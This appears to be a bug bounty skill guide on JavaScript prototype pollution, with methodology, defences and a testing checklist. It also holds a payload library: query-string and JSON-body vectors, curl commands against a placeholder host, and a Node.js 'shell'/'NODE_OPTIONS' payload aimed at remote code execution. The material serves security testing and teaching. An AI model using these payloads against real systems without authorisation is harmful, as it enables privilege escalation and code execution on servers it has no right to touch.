---
name: bb-prototype-pollution
description: "JS object merging: client/server pollution, RCE and XSS gadgets."
---

# Prototype Pollution — Bug Bounty Skill

## Overview

In JavaScript every plain object inherits from `Object.prototype`. Writing to that shared prototype
changes the default value of a property on **every** object in the process. Prototype pollution is the
act of getting untrusted input to do that write.

The write by itself is only a **primitive**. The impact comes later, when unrelated code reads a
property that was never set and receives the attacker's injected default. That read is the **gadget**,
and it can flip an authorization flag, inject an argument into a spawned command, or change a template
or query.

**The polluting merge and the gadget read are usually in different modules.** Auditing either alone
misses the chain — which is exactly why this class is under-reported relative to its severity.

### How the write happens

An untrusted object carries `__proto__`, `constructor`, or `prototype` as a key into:

- a **recursive merge** (`_.merge`, a deep-extend utility, a config merge),
- a **deep clone**,
- a **path-based setter** — `set(obj, "a.b.c", value)` with a request-derived path.

**Path-based setters are the sneaky case**, because the attacker's path can be driven to
`__proto__.polluted` without an explicit `__proto__` appearing in the value at all.

Server-side, this is a **Node.js / server-side TypeScript** problem. Client-side prototype pollution is
the browser cousin: same primitive, different gadgets.

## Techniques & Methodology

### 1. Find the primitive — untrusted keys into a merge or set

Trace request bodies, query strings and parsed JSON into every merge, clone, and path-setter. The
question is not whether the value is attacker-controlled — it is whether the **key path** is.

```javascript
// the vulnerable shape
Object.assign(target, req.body);           // direct
_.merge(target, req.body);                 // recursive merge
set(obj, req.query.path, req.query.value); // path from the request
```

Confirm the key can be `__proto__`, `constructor`, or `prototype` — and check all three, because a
guard on `__proto__` alone is incomplete: **`constructor.prototype` reaches the same shared prototype.**

### 2. Test with the payload shapes for each input format

**URL-based (client-side and any app that parses bracketed query keys):**

```
?__proto__[polluted]=true
?__proto__.polluted=true
?constructor[prototype][polluted]=true
?constructor.prototype.polluted=true
#__proto__[polluted]=true          (hash fragment)
```

Then confirm in the console:

```javascript
console.log(({}).polluted);   // "true" means pollution succeeded
```

**JSON body:**

```bash
curl -X POST http://target.tld/api/merge \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"isAdmin": true}}'
```

### 3. Detect server-side pollution without a full gadget

You need a *reflected* signal that the prototype changed. Three reliable ones:

```
{"__proto__":{"json spaces":10}}     -> response formatting changes = confirmed
```

**Pollute the status code and read it back.** A framework that takes its response status from an object
property will return your polluted value — a self-identifying detector:

```bash
curl -X POST http://target.tld/api/merge \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"status": 510}}'
# if the response status is 510, server-side pollution is confirmed
```

Pick a status code the application would never legitimately return (510, 555) so the signal cannot be
mistaken for normal behaviour.

Once you can see the write land, you have the primitive and can look for the gadget.

### 4. Then find the gadget read

Look for code that reads a property with a **default** and acts on it. Prime gadget classes:

- **Options objects.** A `spawn`, a template render, or a query that reads options where the caller
  omitted one will pick up the polluted default — this is how pollution becomes RCE (a polluted
  `shell`, `argv`, `env`, or a template-engine option such as EJS/Pug/Handlebars `outputFunctionName`).

  The Node.js spawn-options gadget is worth reaching for by name, because the polluted values land
  directly in process execution:

  ```bash
  curl -X POST http://target.tld/api/settings \
    -H "Content-Type: application/json" \
    -d '{"__proto__": {"shell": "/proc/self/exe", "NODE_OPTIONS": "--require /proc/self/environ"}}'
  ```

  `shell` changes which program a later `spawn` uses, and `NODE_OPTIONS` injects a flag into every Node
  process started afterwards — `--require` runs a module at startup. Combined with `env` pollution
  carrying the payload, that is remote code execution from a single JSON body. It requires the
  application to spawn a child process after the pollution lands, so confirm that the process-spawning
  path is reachable.

- **Authorization flags.** A read of `isAdmin`, `role`, `isValid`, or `authenticated` from an object
  that never set it — privilege escalation.
- **Schema / validation flags.** Polluted schema-validation properties bypass input validation.
- **URLs in tracking scripts.** Polluting a property like `transport_url` that an analytics script
  reads can yield DOM XSS via the analytics code path.
- **`toString` / `valueOf`.** Polluting these crashes the application on primitive coercion — a
  denial of service, and the easiest gadget to demonstrate.

### 5. Check the defences that actually hold

- A **null-prototype target** for the merge (`Object.create(null)`).
- Freezing `Object.prototype` (`Object.freeze(Object.prototype)`).
- Schema validation that **rejects unknown keys** rather than merely validating known ones.
- A merge that skips `__proto__`, `constructor` **and** `prototype` — all three.
- `Map` instead of a plain object where the keys are attacker-supplied.

A guard on one key name is not a control.

## Payload / Script Library

Client-side / bracketed-query vectors:

```
?__proto__[polluted]=true
?__proto__.polluted=true
?constructor[prototype][polluted]=true
?constructor.prototype.polluted=true
#__proto__[polluted]=true
```

Verification in the console:

```javascript
console.log(({}).polluted);
```

JSON-body vectors:

```json
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}
{"__proto__": {"json spaces": 10}}
```

Path-setter style (where the path comes from the request):

```
path=__proto__.polluted&value=true
path=constructor.prototype.polluted&value=true
```

The five impact classes worth testing once the primitive lands, in increasing difficulty:

```
1. DOM XSS via analytics   - pollute a URL property an analytics script reads
2. RCE via template engine - pollute EJS/Pug/Handlebars render options
3. Privilege escalation    - pollute isAdmin / role read with a default
4. Schema-validation bypass- pollute validation properties
5. DoS                     - pollute toString / valueOf
```

## Tools

- **Burp Suite** — send JSON bodies with the `__proto__` / `constructor` keys; use Intruder to vary the
  key name against a merge endpoint.
- **Browser DevTools console** — the fastest confirmation for client-side pollution:
  `console.log(({}).polluted)`.
- **DOM Invader** (Burp) — has a dedicated prototype-pollution scanner for client-side gadgets.
- **`curl`** — precise JSON bodies for server-side tests.
- **The application's dependencies** — read the merge/clone utility's source; whether it recurses into
  `__proto__` is visible in the implementation.
- **A watch on response formatting** — the `json spaces` tell is the cheapest server-side detector.

## Testing Checklist

- [ ] Enumerate every merge, deep clone, and path-based setter that takes request-derived data.
- [ ] For each, test whether the **key path** (not just the value) can be attacker-controlled.
- [ ] Test all three key names: `__proto__`, `constructor`, `prototype`.
- [ ] Test each input format: JSON body, query string, bracketed query keys, hash fragment.
- [ ] Confirm the write with a reflected signal (`json spaces`, a status change, a console check).
- [ ] Search for gadget reads: options objects, auth flags, schema flags, analytics URL properties.
- [ ] Attempt the template-engine RCE gadget where a template library is present.
- [ ] Attempt a DoS gadget (`toString`/`valueOf`) as the simplest impact proof.
- [ ] Check whether the merge target has a null prototype or whether `Object.prototype` is frozen.
- [ ] Verify whether schema validation rejects unknown keys.

## Notes & Edge Cases

- **"We don't use `__proto__` anywhere" is the wrong question.** The *attacker* supplies it in the
  request; the question is whether your merge or setter writes it to the prototype.
- **A `__proto__`-only guard is incomplete.** `constructor.prototype` reaches the same shared prototype.
  Guard all three names, or use a null-prototype target.
- **Path-based setters hide the vector.** `set(obj, "a.b.c", v)` with a request-derived path reaches the
  prototype without an explicit `__proto__` in the value — easy to miss in review.
- **The write and the impact are far apart.** Expect to justify the chain across modules; a report that
  only shows the pollution without a gadget read will be rated low.
- **Pollution is process-global and crosses requests.** A single request's pollution can affect
  unrelated concurrent requests until the process restarts. Test on an isolated instance, and treat a
  confirming write as a change to shared state.
- **Client-side pollution needs a client sink.** The same primitive in the browser is only a finding
  when a gadget read reaches a dangerous sink — which is why DOM Invader-style gadget hunting matters.
- **A polluted default is invisible to the caller.** The whole mechanism is that the caller *omitted*
  the property. Grep for optional-parameter reads rather than for the property name.
- **Template engines make this an RCE class.** If EJS, Pug or Handlebars is present, an options-object
  gadget is the highest-value path and worth the effort.
- **Denial of service via `toString` is a legitimate but low-severity proof.** Use it to demonstrate
  the primitive, then keep hunting for a real gadget before reporting.
